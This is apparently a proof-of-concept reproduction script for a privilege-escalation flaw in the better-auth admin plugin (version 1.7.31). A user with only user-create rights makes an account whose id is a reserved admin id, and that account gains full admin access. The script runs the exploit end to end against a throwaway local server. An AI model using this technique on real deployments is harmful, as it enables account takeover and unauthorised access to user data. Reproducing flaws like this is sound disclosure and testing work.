import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { networkInterfaces, tmpdir } from "node:os";
import { join, resolve } from "node:path";

const nodeModulesDir = process.env.BETTER_AUTH_NODE_MODULES;
const packageJsonPath = nodeModulesDir ? join(nodeModulesDir, "better-auth/package.json") : "";
if (!packageJsonPath || !existsSync(packageJsonPath)) {
  console.error("Set BETTER_AUTH_NODE_MODULES to a node_modules containing better-auth@1.7.31");
  process.exit(1);
}
const installedVersion = JSON.parse(readFileSync(packageJsonPath, "utf8")).version;
if (installedVersion !== "1.7.31") {
  console.error(`Expected better-auth@1.7.31, found ${installedVersion}`);
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = Number(process.env.BETTER_AUTH_PORT ?? 33223);
const base = `http://${hostAddress}:${port}`;
const lab = mkdtempSync(join(tmpdir(), "better-auth-admin-field-repro-"));
symlinkSync(resolve(nodeModulesDir), join(lab, "node_modules"), "dir");

writeFileSync(
  join(lab, "server.mjs"),
  `import http from "node:http";
import { betterAuth } from "better-auth";
import { toNodeHandler } from "better-auth/node";
import { admin } from "better-auth/plugins/admin";
import { adminAc, defaultAc, userAc } from "better-auth/plugins/admin/access";

const auth = betterAuth({
  secret: "fedcba9876543210fedcba9876543210",
  emailAndPassword: { enabled: true },
  databaseHooks: {
    user: {
      create: {
        before: async (user) => {
          if (user.email === "creator@example.com") {
            return { data: { ...user, role: "creator" } };
          }
        },
      },
    },
  },
  plugins: [
    admin({
      adminUserIds: ["reserved-admin-id"],
      roles: {
        admin: adminAc,
        user: userAc,
        creator: defaultAc.newRole({ user: ["create"] }),
      },
    }),
  ],
});
const handler = toNodeHandler(auth);
const server = http.createServer((req, res) => handler(req, res));
server.listen(Number(process.env.PORT), process.env.BIND_HOST, () => {
  console.log("READY " + process.env.PUBLIC_BASE);
});
`,
);

const child = spawn(process.execPath, [join(lab, "server.mjs")], {
  cwd: lab,
  env: {
    ...process.env,
    NODE_ENV: "production",
    PORT: String(port),
    BIND_HOST: hostAddress,
    PUBLIC_BASE: base,
  },
  stdio: ["ignore", "pipe", "pipe"],
});
let serverOutput = "";
child.stdout.on("data", (chunk) => {
  serverOutput += chunk;
});
child.stderr.on("data", (chunk) => {
  serverOutput += chunk;
});

const cookieFrom = (response) =>
  response.headers
    .getSetCookie()
    .map((entry) => entry.split(";")[0])
    .join("; ");

const jsonPost = (path, body, cookie) =>
  fetch(`${base}${path}`, {
    method: "POST",
    headers: {
      "content-type": "application/json",
      origin: base,
      ...(cookie ? { cookie } : {}),
    },
    body: JSON.stringify(body),
  });

try {
  const deadline = Date.now() + 15000;
  while (Date.now() < deadline && !serverOutput.includes("READY ")) {
    if (child.exitCode !== null) break;
    await new Promise((resolveWait) => setTimeout(resolveWait, 100));
  }
  if (!serverOutput.includes("READY ")) throw new Error(`Server did not start: ${serverOutput}`);
  console.log(`better-auth=${installedVersion} listening=${base}`);

  console.log("=== 1. sign up low-privileged creator (role has only user:create) ===");
  const creatorSignUp = await jsonPost("/api/auth/sign-up/email", {
    email: "creator@example.com",
    password: "CreatorPass123!",
    name: "Creator",
  });
  console.log(`sign-up [HTTP ${creatorSignUp.status}] ${await creatorSignUp.text()}`);
  const creatorSignIn = await jsonPost("/api/auth/sign-in/email", {
    email: "creator@example.com",
    password: "CreatorPass123!",
  });
  console.log(`sign-in [HTTP ${creatorSignIn.status}] ${await creatorSignIn.text()}`);
  const creatorCookie = cookieFrom(creatorSignIn);

  console.log("=== 2. creator cannot list users (baseline) ===");
  const creatorList = await fetch(`${base}/api/auth/admin/list-users`, {
    headers: { cookie: creatorCookie },
  });
  console.log(`list-users [HTTP ${creatorList.status}] ${await creatorList.text()}`);

  console.log("=== 3. creator calls admin/create-user with reserved adminUserIds id ===");
  const created = await jsonPost(
    "/api/auth/admin/create-user",
    {
      email: "pwned@example.com",
      password: "PwnedPass123!",
      name: "Pwned",
      data: {
        id: "reserved-admin-id",
        emailVerified: true,
        phoneNumberVerified: true,
      },
    },
    creatorCookie,
  );
  console.log(`create-user [HTTP ${created.status}] ${await created.text()}`);

  console.log("=== 4. new account signs in ===");
  const pwnedSignIn = await jsonPost("/api/auth/sign-in/email", {
    email: "pwned@example.com",
    password: "PwnedPass123!",
  });
  console.log(`sign-in [HTTP ${pwnedSignIn.status}] ${await pwnedSignIn.text()}`);
  const pwnedCookie = cookieFrom(pwnedSignIn);

  console.log("=== 5. new account inherits full admin via adminUserIds ===");
  const adminList = await fetch(`${base}/api/auth/admin/list-users`, {
    headers: { cookie: pwnedCookie },
  });
  console.log(`list-users [HTTP ${adminList.status}] ${await adminList.text()}`);
} finally {
  child.kill("SIGTERM");
  await new Promise((resolveExit) => {
    const timer = setTimeout(() => {
      child.kill("SIGKILL");
      resolveExit();
    }, 3000);
    child.once("exit", () => {
      clearTimeout(timer);
      resolveExit();
    });
  });
  rmSync(lab, { recursive: true, force: true });
}
